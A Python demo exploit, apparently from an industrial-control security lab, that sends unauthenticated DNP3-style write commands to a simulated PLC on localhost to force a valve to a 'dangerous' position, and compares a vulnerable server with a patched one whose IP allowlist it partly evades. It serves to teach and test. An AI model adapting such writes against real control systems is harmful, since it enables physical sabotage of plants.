"""
Demo exploit for Vulnerability 1.6 (DNP3 half) - changing PLC values
directly, with no web login and no other vulnerability needed.

Same idea as the Modbus version: no authentication exists at the DNP3
protocol layer, so anyone who can reach the auxiliary PLC's port can
silently drive the valve wherever they like - slowly destabilizing the
plant without ever touching the SCADA web app.

Point map (see plc_dnp3_server.py):
    0 = valve position (%), 1 = flow rate (L/s), 2 = secondary pressure x10

Usage:
    # against the VULNERABLE PLC (default port 20000) - works:
    python3 dnp3_direct_write_attack.py

    # against the PATCHED PLC (port 20001), pretending to be the real
    # SCADA app (127.0.0.1 is allowlisted by default) - still works:
    python3 dnp3_direct_write_attack.py --port 20001

    # against the PATCHED PLC, pretending to be a different host on the
    # network - rejected:
    python3 dnp3_direct_write_attack.py --port 20001 --bind-ip 127.0.0.2
"""
import argparse
import socket
import struct

START_BYTES = b"\x05\x64"
FUNC_READ = 0x01
FUNC_WRITE = 0x02


def crc16(data: bytes) -> int:
    crc = 0xFFFF
    for b in data:
        crc ^= b
        for _ in range(8):
            crc = (crc >> 1) ^ 0xA001 if (crc & 1) else (crc >> 1)
    return crc & 0xFFFF


def build_frame(func_code, point_index, value, dest=1, src=100):
    app = struct.pack(">BBH", func_code, point_index, value & 0xFFFF)
    ctrl = 0xC0
    header = struct.pack(">BHH", ctrl, dest, src)
    length = len(header) + len(app) + 2
    body = struct.pack(">B", length) + header + app
    return START_BYTES + body + struct.pack(">H", crc16(body))


def parse_frame(raw):
    func_code, point_index, value = struct.unpack(">BBH", raw[8:12])
    return func_code, point_index, value


def send(host, port, bind_ip, func_code, point_index, value=0):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    if bind_ip:
        s.bind((bind_ip, 0))
    s.connect((host, port))
    s.sendall(build_frame(func_code, point_index, value))
    resp = s.recv(256)
    s.close()
    return parse_frame(resp)


def run(host, port, bind_ip, dangerous_valve_pct):
    if bind_ip:
        print(f"[*] Connecting as if from {bind_ip} (simulating a non-SCADA host on the network)")
    print(f"[*] Connected directly to the DNP3 PLC at {host}:{port} - no login, no web app involved at all.")

    fc, _, before = send(host, port, bind_ip, FUNC_READ, 0)
    print(f"[*] Valve position before attack: {before}%")

    print(f"[*] Sending a direct DNP3 WRITE to force valve to {dangerous_valve_pct}% ...")
    fc, _, result = send(host, port, bind_ip, FUNC_WRITE, 0, dangerous_valve_pct)

    fc2, _, after = send(host, port, bind_ip, FUNC_READ, 0)
    print(f"[*] Valve position after attack:  {after}%")

    if fc != 0x82 and after == dangerous_valve_pct:
        print("\n[+] ATTACK SUCCEEDED - the PLC accepted an unauthenticated direct write.")
        print("    Slowly forcing a valve open/closed like this, over and over, is exactly the")
        print("    kind of slow, quiet sabotage that's hard to notice without PLC-level monitoring.")
    else:
        print("\n[-] Attack blocked - this PLC rejected the write (patched / IP not allowlisted).")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Direct DNP3 write attack (bypasses the SCADA web app entirely)")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=20000, help="20000 = vulnerable PLC, 20001 = patched PLC")
    parser.add_argument("--bind-ip", default=None, help="Source IP to connect from, e.g. 127.0.0.2 to simulate a different host")
    parser.add_argument("--valve", type=int, default=100, help="Dangerous valve position (%) to inject")
    args = parser.parse_args()
    run(args.host, args.port, args.bind_ip, args.valve)
